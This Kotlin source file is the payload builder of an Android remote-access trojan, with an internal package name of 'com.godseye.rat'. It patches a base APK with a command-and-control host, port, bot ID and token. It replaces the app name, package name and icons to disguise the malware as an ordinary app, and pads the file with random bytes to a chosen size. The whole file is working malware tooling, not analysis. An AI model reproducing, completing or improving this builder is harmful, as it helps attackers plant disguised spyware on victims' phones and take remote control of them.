
package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val targetSizeBytes: Long = 0L
)

object ApkPatcher {

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfgJson = """{"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},"bot_id":"${spec.botId}","gen_id":"${spec.genId}","token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}","path":"/ws"}"""
        val cfgBytes = cfgJson.toByteArray(Charsets.UTF_8)

        val out = File(workDir, "patched_${System.currentTimeMillis()}.apk").apply { delete() }

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    // ── Patch config.json ─────────────────────────────
                    if (name == "assets/config.json") {
                        data = cfgBytes
                    }

                    // ── Patch strings.xml — app label ─────────────────
                    if (name.endsWith("values/strings.xml") && spec.appLabel.isNotBlank()) {
                        var s = data.toString(Charsets.UTF_8)
                        // Replace app_name string value
                        s = s.replace(Regex("""(<string name="app_name">)[^<]*(</string>)""")) {
                            "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}"
                        }
                        // Also replace any placeholder tokens
                        s = s.replace("__APP_NAME__", spec.appLabel)
                        s = s.replace("System Service", spec.appLabel)
                        data = s.toByteArray(Charsets.UTF_8)
                    }

                    // ── Patch AndroidManifest — package name + label ──
                    if (name == "AndroidManifest.xml") {
                        data = patchManifest(data, spec)
                    }

                    // ── Replace icon in every mipmap slot ─────────────
                    if (name.contains("mipmap") && name.endsWith(".png")
                        && spec.iconSet.isNotEmpty()) {
                        // iconSet keys are density names e.g "mdpi","hdpi" etc
                        // or we just use the single icon for all slots
                        val icon = spec.iconSet.values.firstOrNull()
                        if (icon != null) data = icon
                    }

                    writeEntry(zout, name, data, e)
                    zin.closeEntry()
                    e = zin.nextEntry
                }

                // ── Size padding — valid STORED ZIP entry ─────────────
                if (spec.targetSizeBytes > 0) {
                    val current = out.length()
                    val needed  = spec.targetSizeBytes - current - 2048
                    if (needed > 0) {
                        val padBytes = generatePad(needed.coerceAtMost(499L * 1024L * 1024L))
                        val pe = ZipEntry("assets/pad.bin")
                        pe.method = ZipEntry.STORED
                        pe.size   = padBytes.size.toLong()
                        pe.crc    = crc32(padBytes)
                        zout.putNextEntry(pe)
                        zout.write(padBytes)
                        zout.closeEntry()
                    }
                }
            }
        }

        return out.readBytes().also { out.delete() }
    }

    // ── Binary AXML manifest patch — replace package + label strings ──

    private fun patchManifest(data: ByteArray, spec: PatchSpec): ByteArray {
        // Replace string literals in binary XML by scanning for UTF-16LE patterns
        // The package "com.godseye.rat" and label "System Service" appear as UTF-16LE
        var patched = data

        if (spec.pkgName.isNotBlank()) {
            patched = replaceUtf16String(patched, "com.godseye.rat", spec.pkgName)
        }
        if (spec.appLabel.isNotBlank()) {
            patched = replaceUtf16String(patched, "System Service", spec.appLabel)
            patched = replaceUtf16String(patched, "__APP_NAME__",   spec.appLabel)
        }
        return patched
    }

    private fun replaceUtf16String(data: ByteArray, find: String, replace: String): ByteArray {
        val findBytes    = find.toByteArray(Charsets.UTF_16LE)
        val replaceBytes = replace.toByteArray(Charsets.UTF_16LE)

        var i = 0
        val result = java.io.ByteArrayOutputStream(data.size)
        while (i < data.size) {
            if (i + findBytes.size <= data.size &&
                data.copyOfRange(i, i + findBytes.size).contentEquals(findBytes)) {
                // Write replacement, padded or truncated to same byte length
                val padded = ByteArray(findBytes.size) { 0 }
                val len    = minOf(replaceBytes.size, findBytes.size)
                replaceBytes.copyInto(padded, 0, 0, len)
                result.write(padded)
                i += findBytes.size
            } else {
                result.write(data[i].toInt())
                i++
            }
        }
        return result.toByteArray()
    }

    private fun writeEntry(zout: ZipOutputStream, name: String, data: ByteArray, orig: ZipEntry) {
        val entry = ZipEntry(name)
        // Keep original compression method
        if (orig.method == ZipEntry.STORED || name == "resources.arsc" || name.endsWith(".so")) {
            entry.method = ZipEntry.STORED
            entry.size   = data.size.toLong()
            entry.crc    = crc32(data)
        } else {
            entry.method = ZipEntry.DEFLATED
        }
        zout.putNextEntry(entry)
        zout.write(data)
        zout.closeEntry()
    }

    private fun generatePad(size: Long): ByteArray {
        val buf   = ByteArray(size.toInt())
        var state = System.nanoTime() or 1L
        var i     = 0
        while (i < buf.size) {
            state = state xor (state shl 13)
            state = state xor (state ushr 7)
            state = state xor (state shl 17)
            val chunk = minOf(8, buf.size - i)
            for (b in 0 until chunk) buf[i++] = ((state ushr (b * 8)) and 0xFF).toByte()
        }
        return buf
    }

    private fun crc32(b: ByteArray): Long { val c = CRC32(); c.update(b); return c.value }
}
